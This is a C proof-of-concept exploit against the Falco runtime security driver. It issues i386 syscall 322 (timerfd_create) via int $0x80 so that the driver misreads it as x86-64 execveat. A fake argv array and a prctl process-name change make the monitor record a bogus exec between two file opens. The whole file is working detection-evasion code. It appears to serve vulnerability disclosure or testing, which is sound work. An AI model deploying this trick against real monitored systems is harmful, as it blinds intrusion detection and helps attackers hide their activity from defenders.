/* poc3_ia32_322.c - i386 system call number 322 is timerfd_create. Number 322 on x86-64 is execveat.
 * Falco's driver passes i386 number 322 to its execveat handler without translating it.
 * Build: gcc -O1 -o poc3 poc3_ia32_322.c
 *
 *   poc3 <path1> <path2> <comm>
 *     1. open(<path1>)                                                             (control)
 *     2. prctl(PR_SET_NAME, <comm>), then i386 syscall 322 through int $0x80:
 *        timerfd_create(ebx = CLOCK_MONOTONIC, ecx = 0). edx, which timerfd_create ignores,
 *        points at an argv-style array { <comm>, "-c", "true", NULL }.
 *     3. open(<path2>)
 *   One process, no exec, no fork.
 */
#include "poc.h"
#include <sys/mman.h>
#include <sys/prctl.h>

int main(int argc, char **argv) {
	if(argc < 4) {
		fprintf(stderr, "usage: poc3 <path1> <path2> <comm>\n");
		return 2;
	}
	report("before", argv[1], open(argv[1], O_RDONLY));
	sleep(1);

	/* int $0x80 arguments are 32-bit, so the array is placed below 4 GiB */
	char **fake = mmap((void *)0x20000000UL,
	                   4096,
	                   PROT_READ | PROT_WRITE,
	                   MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED_NOREPLACE,
	                   -1,
	                   0);
	if(fake != (char **)0x20000000UL) {
		perror("mmap");
		return 1;
	}
	char *s = (char *)fake + 256;
	strncpy(s, argv[3], 15);
	strcpy(s + 16, "-c");
	strcpy(s + 32, "true");
	fake[0] = s;
	fake[1] = s + 16;
	fake[2] = s + 32;
	fake[3] = NULL;

	prctl(PR_SET_NAME, argv[3]);
	long r;
	__asm__ volatile("int $0x80"
	                 : "=a"(r)
	                 : "a"(322L), "b"(1L), "c"(0L), "d"((long)fake), "S"(0L), "D"(0L)
	                 : "memory", "r8", "r9", "r10", "r11");
	char exe[512] = "?";
	ssize_t l = readlink("/proc/self/exe", exe, sizeof exe - 1);
	exe[l > 0 ? l : 0] = 0;
	printf("KERNEL i386-322 pid=%d int $0x80 nr=322 returned %ld (a timer fd). /proc/self/exe is still %s\n",
	       getpid(),
	       r,
	       exe);
	fflush(stdout);
	sleep(1);

	report("after", argv[2], open(argv[2], O_RDONLY));
	return 0;
}
